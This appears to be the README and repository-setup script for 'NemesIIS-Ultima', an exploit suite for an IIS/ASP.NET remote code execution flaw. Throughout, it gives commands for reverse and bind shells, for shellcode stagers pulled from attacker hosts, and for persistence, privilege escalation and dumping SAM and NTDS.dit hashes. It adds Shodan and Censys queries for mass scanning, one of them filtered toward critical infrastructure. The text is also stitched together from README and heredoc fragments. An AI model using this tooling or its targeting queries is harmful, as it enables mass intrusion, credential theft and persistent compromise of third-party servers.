# NemesIIS-Ultima
CVE-2026-142748 — unauthenticated RCE in IIS + ASP.NET Framework via VB.NET injection into #ExternalSource. Single GET request.

*CVE-2026-142748 — Unauthenticated RCE in IIS + ASP.NET Framework**

[![Python](https://img.shields.io/badge/python-3.7%2B-blue.svg)](https://www.python.org/)
[![License](https://img.shields.io/badge/license-MIT-green.svg)](LICENSE)
[![CVE](https://img.shields.io/badge/CVE-2026--142748-critical-red.svg)](https://nvd.nist.gov/vuln/detail/CVE-2026-142748)
[![CVSS](https://img.shields.io/badge/CVSS-9.8-red.svg)](#vulnerability)

Full exploit suite for CVE-2026-142748. Single GET request injects VB.NET into the `#ExternalSource` filename of a DCS-compressed WinSxS page. Injected `Shared Sub New` runs at compile time, before ASP.NET raises its `leading ..` exception.

Three-gadget chain, one dependency, stdlib only.

---

## Vulnerability

| Field | Value |
|---|---|
| **CVE** | CVE-2026-142748 |
| **CVSS** | 9.8 (Critical) |
| **Component** | Microsoft IIS + .NET Framework |
| **Authentication** | None required |
| **User interaction** | None |
| **Impact** | Remote code execution as IIS apppool identity |

**Affected:** Windows Server 2012 / 2012 R2 / 2016 / 2019 / 2022 / 2025 and Windows 10 / 11 running .NET Framework 3.5 or 4.6.2 through 4.8.1.

**Fixed:** December 2026 .NET Framework cumulative update.

### Chain summary


Gadget A .NET legacy path handling treats "..." as ".." when the path
exceeds 259 chars (FileUtil.IsSuspiciousPhysicalPath weak branch)

Gadget B aspnet_filter.dll cookieless-session savedQuery pointer dangling:
after "/..?" content is counted into PathInfo, smuggling "\..\.."
while Request.Path normalizes to "/"

Gadget C VBCodeGenerator.GenerateLinePragmaStart() does not escape
filenames — a Unicode right quote U+201D closes the VB string
early and the injected code compiles



The injected `Shared Sub New` runs before the `leading ..` exception is raised. One request, one shot.

---

## Features

- **Auto technique negotiation** — `universal`, `page-cookieless`, `page`
- **Command execution** — `exec`, `shell`, `rev`, `bind`, `run`
- **File transfer** — chunked upload, base64 download
- **Persist** — schtasks / reg / minute
- **Privilege escalation** — GodPotato / SweetPotato
- **Loot** — SAM / SYSTEM / SECURITY / NTDS.dit
- **Mass scan** — threaded, JSON output
- **Patch audit** — pre-fix vs post-fix detection
- **Proxy chain** — HTTP CONNECT, SOCKS5, Tor
- **WMI execution** — escapes IIS job object
- **Shellcode loader** — inline and file-based, with keepalive
- **AMSI bypass** — applied to PS reverse shells
- **Session cache** — remembers per target
- **No external dependencies**

---

## Requirements

- Python 3.7+
- Network access to the target
- A listener for `rev` / `escalate`

---

## Installation

```bash
git clone https://github.com/MrDreamReal/NemesIIS-Ultima.git
cd NemesIIS-Ultima
chmod +x nemesiis_ultima.py
python3 nemesiis_ultima.py --help



Quick start

# 1. Confirm the target is vulnerable
python3 nemesiis_ultima.py check -t http://192.168.100.60

# 2. Run one command
python3 nemesiis_ultima.py exec -t http://192.168.100.60 -c "whoami /all"

# 3. Interactive shell
python3 nemesiis_ultima.py shell -t http://192.168.100.60 --shell-type ps

# 4. Reverse shell
python3 nemesiis_ultima.py rev -t http://192.168.100.60 -L 192.168.100.12 -P 20099

# 5. Upload + execute a loader
python3 nemesiis_ultima.py run -t http://192.168.100.60 -f loader.exe

# 6. Upload + execute shellcode (URL download, WMI spawn)
python3 nemesiis_ultima.py run -t http://192.168.100.60 -f stager.bin \
    --method shellcode --stager-url http://192.168.100.12:9090/stager.bin




# License
MIT — see LICENSE


You should see no output (that's success — the file was written).

### 4b. Create SEARCH_QUERIES.md

```bash
cat > SEARCH_QUERIES.md <<'EOF'
# Search Engine Queries — CVE-2026-142748

Reconnaissance queries to identify IIS + ASP.NET targets that may be exposed to CVE-2026-142748.

**Preconditions:** Microsoft-IIS server + ASP.NET Framework 4.x + `X-AspNet-Version` response header.

**Note:** None of these queries prove exploitability. They surface the population. Confirm with `check`.

---

## Shodan

http.headers:"X-AspNet-Version"
text

The canonical query.

"X-Powered-By: ASP.NET"
text

Broader ASP.NET fingerprint.

product:"Microsoft-IIS" http.component:"asp.net"
text

Tighter intersection — IIS product plus ASP.NET component tag.

http.headers:"X-AspNet-Version: 4.0.30319"
text

CLR 4.x version — narrower, only 4.x sites.

product:"IIS"
text

Broad fallback.

---

## FOFA

app="Microsoft-ASP-NET"
text

server="Microsoft-IIS" && header="X-AspNet-Version: 4.0.30319"
text

title="IIS Windows Server" header="ASP.NET"
text

header="Microsoft-IIS" || banner="Microsoft-IIS"
text


---

## Censys

web.endpoints.http.headers:(key:"X-AspNet-Version")
text

web.endpoints.http.headers:(key:"X-AspNet-Version") and web.endpoints.http.status_code:200
text

services.http.response.headers:(key:"X-AspNet-Version")
text


---

## ZoomEye

app="Microsoft-IIS"
text

"X-AspNet-Version: 4.0.30319"
text


---

## Google dorks

site:TARGET.COM inurl:.aspx
inurl:aspnet_client site:TARGET.COM
intitle:"IIS Windows Server"
"X-AspNet-Version" inurl:.aspx
filetype:aspx site:TARGET.COM


Full workflow
1. Collect
bash

# Shodan → hosts
shodan search 'http.headers:"X-AspNet-Version"' --limit 1000 --fields ip_str > hosts.txt

2. Normalize
bash

awk '{print "http://" $1}' hosts.txt > hosts_urls.txt

3. Scan
bash

python3 nemesiis_ultima.py scan -f hosts_urls.txt --workers 30 --output hits.json

4. Confirm
bash

python3 nemesiis_ultima.py check -t http://HIT
python3 nemesiis_ultima.py audit -t http://HIT

5. Exploit
bash

python3 nemesiis_ultima.py shell -t http://HIT --shell-type ps

Filtering tips

Reduce false positives:
text

http.headers:"X-AspNet-Version" http.status:200
http.headers:"X-AspNet-Version" -http.title:"404"

Target critical infrastructure:
text

product:"Microsoft-IIS" http.component:"asp.net" tags:"ics"
product:"Microsoft-IIS" http.component:"asp.net" org:"Amazon"

Recent scan only:
text

http.headers:"X-AspNet-Version" last_scan:30d

Scale context

At time of disclosure:

    ~3.6M hosts on the broad IIS + ASP.NET fingerprint (Shodan)

    ~674K services on an unpatched build (Censys)

    ~557K still unpatched at last observation (Censys)

The population is large. Narrow with filters before scanning.
EOF
text


### 4c. Create LICENSE

```bash
cat > LICENSE <<'EOF'
MIT License

Copyright (c) 2026 [YOUR NAME]

Permission is hereby granted, free of charge, to any person obtaining a copy
of this software and associated documentation files (the "Software"), to deal
in the Software without restriction, including without limitation the rights
to use, copy, modify, merge, publish, distribute, sublicense, and/or sell
copies of the Software, and to permit persons to whom the Software is
furnished to do so, subject to the following conditions:

The above copyright notice and this permission notice shall be included in all
copies or substantial portions of the Software.

THE SOFTWARE IS PROVIDED "AS IS", WITHOUT WARRANTY OF ANY KIND, EXPRESS OR
IMPLIED, INCLUDING BUT NOT LIMITED TO THE WARRANTIES OF MERCHANTABILITY,
FITNESS FOR A PARTICULAR PURPOSE AND NONINFRINGEMENT. IN NO EVENT SHALL THE
AUTHORS OR COPYRIGHT HOLDERS BE LIABLE FOR ANY CLAIM, DAMAGES OR OTHER
LIABILITY, WHETHER IN AN ACTION OF CONTRACT, TORT OR OTHERWISE, ARISING FROM,
OUT OF OR IN CONNECTION WITH THE SOFTWARE OR THE USE OR OTHER DEALINGS IN THE
SOFTWARE.

---

AUTHORIZED USE ONLY

This software is provided for authorized security testing only. Use against
systems you own or have written authorization to test. Unauthorized use
against third-party systems is illegal in most jurisdictions, including
under the US Computer Fraud and Abuse Act (CFAA), UK Computer Misuse Act,
and equivalent laws worldwide.

By using this software, you accept full responsibility for ensuring you
have the legal authorization to test the target system.
EOF

4d. Create .gitignore
bash

cat > .gitignore <<'EOF'
# Session cache
.nemesiis_ultima_cache.json

# Python
__pycache__/
*.py[cod]
*.so
.Python
venv/
env/

# IDE
.vscode/
.idea/
*.swp
*.swo

# Loot / output
loot_*
sc_debug_*.log
*.hiv
*.dit
hosts.txt
hosts_urls.txt
hits.json

# OS
.DS_Store
Thumbs.db
EOF

4e. Create docs/USAGE.md
bash

cat > docs/USAGE.md <<'EOF'
# Full Usage Guide

Complete command reference for NemesIIS Ultima.

---

## Global options

| Flag | Effect |
|---|---|
| `-t, --target URL` | Target URL (required) |
| `--timeout N` | Socket timeout, default 15s |
| `--proxy URL` | HTTP CONNECT or SOCKS5 tunnel |
| `--tor` | Shorthand for `socks5://127.0.0.1:9050` |
| `--verify-tls` | Enforce cert validation |
| `--user-agent STR` | Override User-Agent |
| `--base-path /app` | Virtual directory |
| `--technique auto\|universal\|page-cookieless\|page` | Force technique |
| `--winsxs NAME` | Pin a specific WinSxS directory |
| `--winsxs-file PATH` | Load candidates from a file |
| `--short-names` | Use 8.3 short names |
| `--page /x.aspx` | Webroot page for page techniques |
| `--page-path PATH` | Full path (skips enumeration) |
| `--dots N` | `...` count, default 8 |
| `--max-segment N` | Client-side segment limit, default 4096 |
| `--nonce HEX` | Pin the 8-hex nonce |
| `--read-retries N` | Readback retry count, default 5 |
| `--shell-type cmd\|ps` | Shell mode for exec/shell |
| `--temp-dir PATH` | Temp directory on target |
| `--am-si` | AMSI bypass preamble |
| `--dry-run` | Print requests, send nothing |
| `--verbose` | Dump response details |
| `--no-cleanup` | Keep temp files |
| `--jitter N` | Random delay between requests |

---

## Subcommands

### check

Detect only. Walks the WinSxS table, looks for the RCE marker.

```bash
python3 nemesiis_ultima.py check -t http://TARGET

exec

Run one command.
bash

python3 nemesiis_ultima.py exec -t http://TARGET -c "whoami /all"
python3 nemesiis_ultima.py exec -t http://TARGET --shell-type ps -c "Get-Process"

shell

Interactive loop. cwd tracked across commands.
bash

python3 nemesiis_ultima.py shell -t http://TARGET
python3 nemesiis_ultima.py shell -t http://TARGET --shell-type ps

run

Upload + execute a binary. Auto-detects method from extension.
bash

python3 nemesiis_ultima.py run -t http://TARGET -f loader.exe
python3 nemesiis_ultima.py run -t http://TARGET -f loader.exe --method wmi-ps
python3 nemesiis_ultima.py run -t http://TARGET -f loader.exe --method schtasks
python3 nemesiis_ultima.py run -t http://TARGET -f stager.bin --method shellcode \
    --stager-url http://ATTACKER:9090/stager.bin
python3 nemesiis_ultima.py run -t http://TARGET -f stager.bin --method shellcode
python3 nemesiis_ultima.py run -t http://TARGET -f stager.bin \
    --method shellcode-direct --stager-url http://ATTACKER:9090/stager.bin
python3 nemesiis_ultima.py run -t http://TARGET -f stager.bin \
    --method shellcode --stager-url http://ATTACKER:9090/stager.bin --debug-loader

rev

Reverse shell.
bash

python3 nemesiis_ultima.py rev -t http://TARGET -L ATTACKER_IP -P 20099
python3 nemesiis_ultima.py rev -t http://TARGET -L auto -P 20099

bind

Target listens, you connect.
bash

python3 nemesiis_ultima.py bind -t http://TARGET -P 4444

recon

One-shot host enumeration.
bash

python3 nemesiis_ultima.py recon -t http://TARGET
python3 nemesiis_ultima.py recon -t http://TARGET --shell-type ps

upload

Chunked upload via headers.
bash

python3 nemesiis_ultima.py upload -t http://TARGET -f ./file -p "C:\Windows\Temp\file"

download

Base64 download.
bash

python3 nemesiis_ultima.py download -t http://TARGET -p "C:\path\file" -f ./local

persist
bash

python3 nemesiis_ultima.py persist -t http://TARGET -L ATTACKER_IP -P 20099 --method schtasks
python3 nemesiis_ultima.py persist -t http://TARGET -L ATTACKER_IP -P 20099 --method reg
python3 nemesiis_ultima.py persist -t http://TARGET -L ATTACKER_IP -P 20099 --method minute

escalate

Privilege escalation via GodPotato / SweetPotato.
bash

python3 nemesiis_ultima.py escalate -t http://TARGET --potato GodPotato.exe \
    --rev-lhost ATTACKER_IP --rev-lport 20099
python3 nemesiis_ultima.py escalate -t http://TARGET --potato GodPotato.exe -c "whoami"

Get GodPotato: https://github.com/BeichenDream/GodPotato/releases
loot

Dump SAM / SYSTEM / SECURITY / NTDS.dit. Needs SYSTEM.
bash

python3 nemesiis_ultima.py loot -t http://TARGET

Crack:
bash

secretsdump.py -sam loot_sam.hiv -system loot_system.hiv -security loot_security.hiv LOCAL
secretsdump.py -ntds "loot_Active Directory_ntds.dit" -system loot_registry_SYSTEM LOCAL

audit

Patch level from error page. No exploit sent.
bash

python3 nemesiis_ultima.py audit -t http://TARGET

scan

Mass scan.
bash

python3 nemesiis_ultima.py scan -f hosts.txt --workers 30 --output hits.json

Full attack chain example
bash

# 1. Confirm
python3 nemesiis_ultima.py check -t http://192.168.100.60

# 2. Baseline
python3 nemesiis_ultima.py exec -t http://192.168.100.60 -c "whoami"

# 3. Recon
python3 nemesiis_ultima.py recon -t http://192.168.100.60 | tee recon.txt

# 4. Check privileges
python3 nemesiis_ultima.py exec -t http://192.168.100.60 -c "whoami /priv"

# 5. Escalate
python3 nemesiis_ultima.py escalate -t http://192.168.100.60 \
    --potato GodPotato.exe --rev-lhost 192.168.100.12 --rev-lport 20099

# 6. Persist
python3 nemesiis_ultima.py persist -t http://192.168.100.60 \
    -L 192.168.100.12 -P 20099 --method schtasks

# 7. Loot
python3 nemesiis_ultima.py loot -t http://192.168.100.60

# 8. Crack
secretsdump.py -ntds "loot_Active Directory_ntds.dit" -system loot_registry_SYSTEM LOCAL




